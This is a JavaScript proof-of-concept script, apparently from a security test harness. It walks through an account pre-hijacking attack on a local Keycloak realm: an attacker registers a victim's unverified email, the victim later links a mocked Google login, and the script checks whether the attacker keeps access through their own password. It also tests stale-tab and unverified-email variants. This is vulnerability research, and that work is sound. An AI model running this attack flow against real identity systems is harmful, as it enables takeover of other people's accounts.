// An attacker registers the victim's address with a password and never verifies. The victim then uses Google.
import { createRealm, admin, findUsers, App, Browser, claims, brief, reporter, mailTo, nextSocialUser, idp, PASSWORD } from "./lib.mjs"
const r = reporter("04c-attacker")
const where = (p) => (p.status === 0 ? `back in the app: ${p.url.split("?")[0]}` : `${p.status} "${p.text.slice(0, 330)}" fields=${JSON.stringify(p.visibleFields)}`)
r.log("Keycloak 26.8.4 asks only for the email at registration when verifyEmail is on; the password comes after the link")
const realm = await createRealm("tc-attack"), app = new App(realm), email = "victim@example.test"
const attacker = new Browser(), victim = new Browser()
let l = await attacker.go(app.authUrl()); const reg = await attacker.go(new URL(l.link("registration"), l.url).href)
r.log("attacker registers", where(await attacker.submit(reg, { email })))
let [u] = await findUsers(realm, email); r.log("account state", { emailVerified: u.emailVerified, requiredActions: u.requiredActions })
const m1 = await mailTo(email); r.log("mail the victim receives", `${m1.subject} | ${m1.text.replace(/\s+/g, " ").slice(0, 220)}`)
await nextSocialUser({ sub: "g-victim", email, email_verified: true })
l = await victim.go(app.authUrl()); let p = await victim.go(new URL(l.link("broker/google"), l.url).href); r.log("victim with Google", where(p))
p = await victim.submit(p, { submitAction: "linkAccount" }, (f) => f.inputs.some((i) => i.value === "linkAccount")); r.log("victim chooses to link", where(p))
const m2 = await mailTo(email, { after: 1 }); r.log("second mail", m2.subject)
p = await victim.go(m2.link); r.log("victim opens the link", where(p))
const m3 = await mailTo(email, { after: 2 }); r.log("third mail, sent on its own", m3?.subject ?? "none")
if (m3) { p = await victim.go(m3.link); r.log("victim opens the third mail", where(p)) }
if (p.visibleFields.includes("password-new")) { p = await victim.submit(p, { "password-new": "Victim-Password-9999", "password-confirm": "Victim-Password-9999" }); r.log("victim sets a password although they use Google", where(p)) }
;[u] = await findUsers(realm, email); r.log("account state", { emailVerified: u.emailVerified, requiredActions: u.requiredActions, linked: (await admin("GET", `/${realm}/users/${u.id}/federated-identity`)).map((f) => f.identityProvider), credentials: (await admin("GET", `/${realm}/users/${u.id}/credentials`)).map((c) => c.type) })
if (p.status === 0) r.log("victim is signed in as", String(claims((await app.exchange(p)).access_token).sub === u.id))
const back = await app.passwordLogin(new Browser(), email); r.log("ATTACKER signs in with their own password", where(back))
if (back.status === 0) r.log("attacker gets tokens for the victim's account", String(claims((await app.exchange(back)).access_token).sub === u.id))

r.h("variant: the victim clicks the attacker's verification mail (in another browser) while the attacker's tab stays open")
{
  const email = "victim2@example.test", evil = new Browser(), app = new App(realm)
  const l = await evil.go(app.authUrl()), reg = await evil.go(new URL(l.link("registration"), l.url).href), tab = await evil.submit(reg, { email })
  const m = await mailTo(email), v = new Browser(); let q = await v.go(m.link); r.log("victim opens the link", where(q))
  const go = q.links.find((x) => /action-token/.test(x.href ?? "")); if (go) { q = await v.go(new URL(go.href, q.url).href); r.log("victim confirms", where(q)) }
  const [u] = await findUsers(realm, email); r.log("account state", { emailVerified: u.emailVerified, requiredActions: u.requiredActions })
  r.log("attacker reloads the old tab", where(await evil.go(tab.url)))
  const again = await evil.go(app.authUrl()); r.log("attacker signs in again", again.status === 0 ? "IN" : where(await evil.submit(again, { username: email, password: PASSWORD })))
}
r.h("provider says email_verified=false while trustEmail is on")
for (const [alias, trust] of [["google", true], ["apple", true]]) {
  await nextSocialUser({ sub: `unv-${alias}`, email: `unverified-${alias}@example.test`, ...(alias === "google" && { email_verified: false }) })
  const b = new Browser(); l = await b.go(app.authUrl()); r.log(`${alias}, claim ${alias === "google" ? "false" : "absent"}`, where(await b.go(new URL(l.link(`broker/${alias}`), l.url).href)))
}
r.save()
